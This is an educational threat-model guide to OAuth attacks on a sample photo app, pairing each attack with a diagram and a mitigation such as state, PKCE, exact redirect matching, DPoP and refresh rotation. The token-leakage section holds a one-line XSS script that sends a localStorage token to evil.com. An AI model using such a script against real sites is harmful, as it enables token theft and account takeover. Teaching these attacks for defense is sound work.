# OAuth Security — Threat Model & Attacks

> **The goal of this file:** OAuth's failures are almost never in the cryptography — they're in the *choreography*. A code delivered to the wrong URL, a response accepted without proof it belongs to this session, a token that lives somewhere JavaScript can read it. This file walks the OAuth attack surface the way an attacker does: front channel, back channel, redirect, storage. For each attack you get the narrative, a diagram, and the specific mitigation that closes it. Everything is grounded in **PhotoVault** — a photo-sharing app where the Client (`http://localhost:8000`) wants delegated access to a user's albums held by the Resource Server (`http://localhost:7000`), brokered by the Authorization Server (`http://localhost:9000`).
>
> Complements the Keycloak-flavored deep dive in [[../PLATFORM/AUTHN_AUTHZ/10_ATTACK_SURFACE]]. This file stands on its own.

---

## The Attack Surface

Every OAuth deployment has four places an attacker can push on. Knowing which surface an attack lives on tells you which defense category applies.

```mermaid
flowchart TD
    subgraph FC["FRONT CHANNEL — the browser"]
        direction TB
        F1["Authorization request<br/>(redirect to AS)"]
        F2["Authorization response<br/>(redirect back with code)"]
        F1 --> F2
    end

    subgraph RD["REDIRECT — where the code lands"]
        R1["redirect_uri matching"]
        R2["open redirect / exfiltration"]
    end

    subgraph BC["BACK CHANNEL — server to server"]
        B1["Code to token exchange"]
        B2["Token introspection / refresh"]
    end

    subgraph ST["TOKEN STORAGE & USE"]
        S1["Where tokens live<br/>(localStorage, cookie, memory)"]
        S2["How tokens are sent<br/>(header, URL, fragment)"]
    end

    ATTACKER["🗡️ Attacker"]

    ATTACKER -->|"CSRF, code injection,<br/>mix-up"| FC
    ATTACKER -->|"manipulation,<br/>open redirect"| RD
    ATTACKER -->|"code interception,<br/>replay"| BC
    ATTACKER -->|"XSS, leakage,<br/>bearer theft"| ST

    style ATTACKER fill:#fee2e2,stroke:#dc2626
    style FC fill:#dbeafe,stroke:#2563eb
    style RD fill:#fef3c7,stroke:#d97706
    style BC fill:#dcfce7,stroke:#16a34a
    style ST fill:#fce7f3,stroke:#db2777
```

**The load-bearing insight:** the front channel is *hostile territory*. Every value that travels through the browser — the authorization request, the code, the state — is visible to and manipulable by anyone who controls the page, the network, or a sibling app. OAuth security is the discipline of never trusting the front channel to carry a secret, and always proving that what came back through it belongs to the request that went out.

---

## CSRF via Missing `state`

### The attack

The `state` parameter is a CSRF token for the OAuth dance. Without it, the Client cannot tell *its own pending flow* apart from a flow an attacker started. The classic exploit is **authorization code injection for account takeover via linking**: the attacker runs the flow far enough to obtain a valid authorization code bound to *the attacker's* identity at the AS, then tricks the victim's browser into completing the Client's callback with that code. The Client, having no way to know the code is foreign, links the attacker's identity into the victim's already-authenticated PhotoVault session. Now the attacker's credentials open the victim's account.

```mermaid
sequenceDiagram
    autonumber
    actor Attacker
    actor Victim
    participant Browser as "Victim Browser"
    participant Client as "PhotoVault Client<br/>localhost:8000"
    participant AS as "Auth Server<br/>localhost:9000"

    Attacker->>AS: Start flow, authenticate as attacker
    AS-->>Attacker: code=ATTACKER_CODE (bound to attacker)
    Note over Attacker: Does NOT redeem it.<br/>Crafts a callback URL.
    Attacker->>Victim: Phishing link:<br/>localhost:8000/callback?code=ATTACKER_CODE
    Victim->>Browser: clicks link
    Browser->>Client: GET /callback?code=ATTACKER_CODE
    Client->>AS: exchange ATTACKER_CODE
    AS-->>Client: tokens for ATTACKER identity
    Note over Client: No state to check —<br/>Client believes this is<br/>the victim's own flow
    Client->>Client: link attacker identity<br/>into victim session
    Note over Victim,Attacker: Attacker now logs in with<br/>own creds → owns victim account
```

> **Mitigation:** Generate `state = secrets.token_urlsafe(32)` before every authorization request and store it **server-side, bound to the victim's session**. On callback, pop the stored value and require an exact match before touching the code. A code arriving with no matching session-bound `state` is by definition not from a flow this browser started — reject it. `state` must be unguessable random bytes, never derived from user data (it is visible in the URL and history). See [[04_PKCE]] — PKCE also happens to defeat this injection variant because the attacker's code can't be redeemed without the verifier the *victim's* client generated.

---

## Authorization Code Interception (Public / Mobile Clients)

### The attack

Public clients — SPAs and native/mobile apps — have no client secret, so the authorization code is the *only* credential in the token exchange. On mobile and desktop, custom URL schemes (`photovault://callback`) and even loopback ports are not exclusive: a malicious app on the same device can register the same redirect handler. When PhotoVault's mobile app starts a login, the OS may deliver the authorization-response redirect — carrying the code — to the attacker's app instead. The attacker then redeems the code at the token endpoint with the public `client_id` and gets real tokens.

```mermaid
sequenceDiagram
    autonumber
    participant Legit as "PhotoVault App<br/>(public client)"
    participant OS as "Mobile OS"
    participant AS as "Auth Server<br/>localhost:9000"
    participant Evil as "Malicious App<br/>(same device)"

    Legit->>AS: /authorize (no code_challenge)
    AS->>OS: redirect photovault://callback?code=ABC
    Note over OS,Evil: Evil also registered<br/>photovault://callback
    OS->>Evil: delivers code=ABC to attacker app
    Evil->>AS: POST /token code=ABC,<br/>client_id=photovault (public, no secret)
    AS-->>Evil: access_token + refresh_token
    Note over Evil: Attacker holds the victim's tokens
```

> **Mitigation:** **PKCE** (Proof Key for Code Exchange, RFC 7636). The legitimate client generates a random `code_verifier`, sends only its SHA-256 hash (`code_challenge`, `S256` method) in the authorization request, and presents the raw `code_verifier` at token exchange. The AS binds the code to the challenge and rejects any redemption where `SHA256(verifier) != challenge`. The intercepted code is inert — the attacker never saw the verifier, which never left the legitimate app. Full mechanism in [[04_PKCE]]. Always `S256`, never `plain`.

---

## `redirect_uri` Manipulation / Open Redirect

### The attack

The `redirect_uri` decides *where the authorization code is delivered*. If the AS validates it loosely — prefix match, wildcard, or trusting an open redirect on an allowed origin — an attacker can steer the code to a URL they control. Two flavors: (1) register or supply a `redirect_uri` that isn't the real callback, or (2) abuse an **open redirect** *on the legitimate host* so the AS's redirect to `localhost:8000/redirect?next=…` bounces the code onward to `evil.com`. Loose matching (`localhost:8000/*`, subdomains, path traversal like `/callback/../open`) is the recurring root cause.

```mermaid
sequenceDiagram
    autonumber
    actor Victim
    participant AS as "Auth Server<br/>localhost:9000"
    participant Legit as "localhost:8000<br/>(has open redirect at /r)"
    participant Evil as "evil.com"

    Victim->>AS: /authorize redirect_uri=<br/>localhost:8000/r?next=evil.com
    Note over AS: Wildcard/prefix match →<br/>URI accepted
    AS->>Victim: 302 to localhost:8000/r?<br/>next=evil.com&code=ABC
    Victim->>Legit: GET /r?next=evil.com&code=ABC
    Legit->>Victim: 302 to evil.com?code=ABC<br/>(open redirect forwards it)
    Victim->>Evil: GET /?code=ABC
    Note over Evil: Attacker harvests code<br/>from query / Referer
```

> **Mitigation:** **Exact-string allowlist matching of the full `redirect_uri`** at the AS — no wildcards, no prefix or subdomain matching, no path normalization tricks. Register `http://localhost:8000/callback` and match it character-for-character. Independently, eliminate open redirects on the callback host (no unvalidated `next=`/`returnTo=` parameters), and re-validate the `redirect_uri` in the token exchange against the value bound to the code. OAuth 2.1 makes exact matching mandatory — see [[10_OAUTH_2.1_AND_PRODUCTION]].

---

## Token Leakage

### The attack

Access tokens are usually **bearer tokens** — whoever holds one *is* the caller. So any place a token gets copied is a place it can leak:

- **URL fragments (implicit flow):** the legacy implicit flow returns the token in `#access_token=…`. Fragments land in browser history and can leak via scripts on the page.
- **Query strings:** `GET /albums?token=…` writes the token into server access logs, proxy logs, and analytics.
- **`Referer` header:** if a page holds the token in its URL and links out, the browser forwards the whole URL — token included — to the third-party site.
- **Browser history:** anything in a URL persists on the device.
- **XSS stealing from `localStorage`:** the big one for SPAs. If tokens sit in `localStorage`, one injected script exfiltrates them with `fetch("//evil.com?t=" + localStorage.access_token)`. `localStorage` is readable by *any* JavaScript on the origin.

```mermaid
sequenceDiagram
    autonumber
    participant Evil as "Attacker script<br/>(injected via XSS)"
    participant Page as "PhotoVault SPA<br/>localhost:8000"
    participant LS as "localStorage"
    participant Exfil as "evil.com"

    Note over Page: Token stored in localStorage<br/>(readable by any JS on origin)
    Evil->>Page: XSS payload executes in page context
    Evil->>LS: localStorage.getItem("access_token")
    LS-->>Evil: eyJhbGciOi...
    Evil->>Exfil: fetch("//evil.com?t=" + token)
    Note over Exfil: Attacker replays the<br/>bearer token as the victim
```

> **Mitigation:** Prefer the **Authorization Code flow with PKCE over the implicit flow** so tokens never ride in fragments. Never place tokens in query strings; always send `Authorization: Bearer …`. Set `Referrer-Policy: strict-origin-when-cross-origin`. For SPAs, keep tokens out of `localStorage` entirely — use **httpOnly cookies** (invisible to JS) or, better, a **Backend-For-Frontend (BFF)** that holds tokens server-side and hands the browser only a session cookie. Enforce a strict **CSP** to shrink the XSS surface, and keep **access-token lifetimes short** so a leaked token dies fast. Storage decision tree and BFF pattern in [[10_OAUTH_2.1_AND_PRODUCTION]].

---

## Mix-Up Attack

### The attack

A mix-up attack targets clients that talk to **more than one Authorization Server** (e.g. PhotoVault offers "login with AS-A" *and* "login with AS-B"). The attacker's goal is to confuse the Client about **which AS a given authorization response came from**, so the Client sends a code minted by an honest AS to the *attacker's* AS token endpoint — or redeems an attacker-issued code as if it were honest. It typically starts with the attacker manipulating which AS the user is sent to, then relies on the Client using a single shared `redirect_uri` and no signal identifying the responding AS. The Client, seeing a code arrive at its one callback, guesses the wrong issuer and leaks the code (with its client credentials) to the wrong party.

```mermaid
sequenceDiagram
    autonumber
    actor Victim
    participant Client as "PhotoVault Client<br/>localhost:8000"
    participant Honest as "Honest AS<br/>localhost:9000"
    participant Evil as "Attacker AS"

    Victim->>Client: "Log in" (attacker influences choice)
    Note over Client: Client thinks: Evil AS
    Client->>Victim: redirect to Honest AS<br/>(attacker swapped target)
    Victim->>Honest: authenticate
    Honest->>Client: /callback?code=HONEST_CODE
    Note over Client: Single redirect_uri,<br/>no issuer signal →<br/>assumes code is from Evil AS
    Client->>Evil: POST /token code=HONEST_CODE<br/>+ client credentials
    Note over Evil: Attacker now holds an<br/>honest code + client secret
```

> **Mitigation:** Require the AS to return an **`iss` (issuer) identifier in the authorization response** (RFC 9207) and have the Client verify it matches the AS it *intended* to use before redeeming the code. Belt and braces: give **each AS its own distinct `redirect_uri`**, so the callback path itself unambiguously identifies the responding issuer. OIDC's `id_token` `iss` claim gives a related check post-exchange — see [[08_OIDC]].

---

## Token Replay / Stolen Bearer Token

### The attack

Because a bearer token is a "whoever holds it, wins" credential, an attacker who obtains one by *any* means — leakage, a compromised proxy, a logging sink, a malicious dependency — can **replay** it against the Resource Server until it expires. Nothing in a plain bearer token ties it to the client that was supposed to use it, so the RS cannot distinguish the legitimate holder from a thief.

```mermaid
sequenceDiagram
    autonumber
    participant Evil as "Attacker"
    participant RS as "Resource Server<br/>localhost:7000"

    Note over Evil: Obtained a valid bearer<br/>access token (any leak path)
    Evil->>RS: GET /albums<br/>Authorization: Bearer eyJ...
    RS->>RS: validate signature, exp, aud
    Note over RS: All checks pass —<br/>token is a bearer,<br/>no binding to a holder
    RS-->>Evil: 200 victim's albums
```

> **Mitigation:** Layered. (1) **Audience restriction (`aud`)** so a token for the PhotoVault API can't be replayed at a different service. (2) **Short `exp`** so the replay window is minutes, not days. (3) **Sender-constrained tokens** — the real fix. A *sender-constrained* (a.k.a. proof-of-possession) token is bound to a key the legitimate client holds; the RS accepts it only when the caller proves possession of that key, so a stolen token alone is useless.
>
> Two standards do this:
> - **DPoP (RFC 9449):** the client generates a key pair and sends a signed `DPoP` proof JWT (with method, URI, timestamp, `jti`) alongside the token. The token's `cnf.jkt` claim pins the client's public-key thumbprint. The RS verifies the proof was signed by the matching private key — which the attacker never stole.
> - **mTLS (RFC 8705):** the token is bound to the client's TLS client certificate; the RS checks the certificate on the connection matches the binding.
>
> DPoP internals and validation are in [[../PLATFORM/AUTHN_AUTHZ/10_ATTACK_SURFACE]]; token structure in [[06_TOKENS_DEEP]].

---

## Refresh Token Theft

### The attack

Refresh tokens are long-lived and mint fresh access tokens — a stolen one is a durable foothold. If a refresh token leaks (from storage, a backup, an exfiltrated `localStorage`) and refresh tokens are **static** (reusable indefinitely), the attacker can silently rotate new access tokens for weeks, invisibly co-existing with the legitimate user.

```mermaid
sequenceDiagram
    autonumber
    participant Legit as "Legit Client"
    participant Evil as "Attacker (stole RT1)"
    participant AS as "Auth Server<br/>localhost:9000"

    Legit->>AS: refresh with RT1
    AS-->>Legit: AT2 + RT2 (RT1 now retired)
    Note over Evil: Later, attacker replays<br/>the stolen RT1
    Evil->>AS: refresh with RT1
    AS->>AS: RT1 already consumed →<br/>REUSE DETECTED
    AS-->>Evil: reject
    AS->>AS: revoke entire token family<br/>(RT2 and descendants)
    Note over Legit,Evil: Both parties forced to<br/>re-authenticate — theft contained
```

> **Mitigation:** **Refresh token rotation with reuse detection.** Each refresh issues a new refresh token and *retires the old one*. If a retired (already-used) refresh token is ever presented again, the AS treats it as evidence of theft and **revokes the whole token family**, forcing re-authentication. This bounds the damage: whichever party replays the stale token trips the alarm. Rotation is mandatory for public clients under OAuth 2.1. Lifecycle and revocation semantics in [[06_TOKENS_DEEP]].

---

## Consent Phishing

### The attack

Consent phishing skips the technical exploits and attacks the *human* approval step. The attacker registers a legitimate-looking OAuth client — "PhotoVault Backup Pro" — and sends victims a genuine, correctly-signed authorization URL from the real AS requesting broad scopes (`albums:read albums:write offline_access`). Because the AS and the consent screen are authentic, nothing looks phishy; the victim clicks "Allow" and hands a *real* token with real scopes to the attacker's app. This is how many "malicious OAuth app" breaches work — no password is ever stolen; the user is tricked into *granting* access.

```mermaid
sequenceDiagram
    autonumber
    actor Victim
    participant AS as "Auth Server<br/>localhost:9000"
    participant Evil as "Evil App<br/>PhotoVault Backup Pro"

    Evil->>Victim: email: "Enable backups →"<br/>(real AS authorize URL,<br/>scope=albums:write offline_access)
    Victim->>AS: opens link, authenticates (real AS)
    AS->>Victim: consent screen<br/>(genuine — looks trustworthy)
    Victim->>AS: clicks "Allow"
    AS->>Evil: code → tokens with real scopes
    Note over Evil: Attacker's app now has<br/>legitimate delegated access<br/>to victim's albums
```

> **Mitigation:** Defense is organizational, not just protocol. Use **verified/publisher-vetted clients** so unknown apps can't request sensitive scopes. Show a **clear, granular consent screen** — plain-language scope descriptions, publisher identity, and warnings for high-risk scopes like `offline_access` or write access. Enforce **admin consent policies** for tenant-wide or sensitive scopes so an individual user can't grant them alone. Apply least-privilege scoping and give users a self-service dashboard to review and revoke third-party grants. Scope design in [[../PLATFORM/AUTHN_AUTHZ/09_ZERO_TRUST]].

---

## The Standard That Ties This Together: RFC 9700

Everything above is codified in **RFC 9700 — Best Current Practice for OAuth 2.0 Security** (which supersedes the earlier Security BCP draft). It exists because the original OAuth 2.0 spec (RFC 6749, 2012) left too many choices to implementers, and attackers systematically exploited the insecure defaults. RFC 9700 turns "you probably should" into "you must":

```mermaid
flowchart LR
    RFC["RFC 9700<br/>Security BCP"]
    RFC --> A["PKCE for every<br/>code-flow client"]
    RFC --> B["Exact redirect_uri<br/>matching"]
    RFC --> C["No implicit flow<br/>no token in fragment"]
    RFC --> D["No ROPC<br/>(password grant)"]
    RFC --> E["Refresh rotation or<br/>sender-constraint"]
    RFC --> F["iss in authz response<br/>(anti mix-up)"]

    RFC ==> R21["OAuth 2.1<br/>bakes these into<br/>the baseline spec"]

    style RFC fill:#fef3c7,stroke:#d97706
    style R21 fill:#dcfce7,stroke:#16a34a
```

**OAuth 2.1** is the consolidation move: instead of "RFC 6749 plus a stack of security errata you have to remember," 2.1 folds RFC 9700's mandates directly into a single coherent baseline — PKCE always, implicit and ROPC removed, exact redirect matching, no bearer tokens in query strings, sender-constrained or rotated refresh tokens for public clients. If you build to OAuth 2.1, most of the attacks in this file are structurally impossible rather than merely discouraged. That is the subject of [[10_OAUTH_2.1_AND_PRODUCTION]].

---

## Attack → Mitigation Cheat Sheet

| Attack | Surface | Primary mitigation |
|---|---|---|
| CSRF / code injection | Front channel | `state` bound to session (+ PKCE) |
| Code interception | Back channel | PKCE (`S256`) |
| `redirect_uri` manipulation | Redirect | Exact-match allowlist, kill open redirects |
| Token leakage | Storage / front channel | Code flow not implicit, httpOnly/BFF, short `exp`, CSP |
| Mix-up | Front channel | `iss` in response, distinct `redirect_uri` per AS |
| Bearer replay | Storage / use | `aud`, short `exp`, DPoP / mTLS |
| Refresh theft | Storage | Rotation + reuse detection |
| Consent phishing | Human | Verified clients, granular consent, admin policy |

---

## Check Your Understanding

1. PhotoVault's callback exchanges any `code` it receives for tokens and logs the user in — there is no `state` check. Walk through exactly how an attacker turns this into an account-takeover, and explain why "the code was valid and the exchange succeeded" is not evidence that the flow was legitimate.

2. A teammate says, "We're a server-side web app with a client secret, so PKCE and the interception attack don't apply to us." Are they right that interception is harder? Given RFC 9700 / OAuth 2.1, should they add PKCE anyway, and why?

3. Your AS is configured with Valid Redirect URIs = `http://localhost:8000/*`. Describe two distinct ways an attacker can get an authorization code delivered somewhere you don't control, and give the exact config change that closes both.

4. Explain "sender-constrained token" to a colleague in two sentences, then contrast how DPoP and mTLS each achieve it. Why does audience restriction alone *not* stop replay by an attacker who stole a token meant for your API?

5. Your SPA keeps the access token in `localStorage` "because it's convenient across tabs," behind a strict CSP. Rank the risk, name the specific attack that CSP is meant to blunt, and describe the storage architecture you'd move to and what the browser holds after the change.
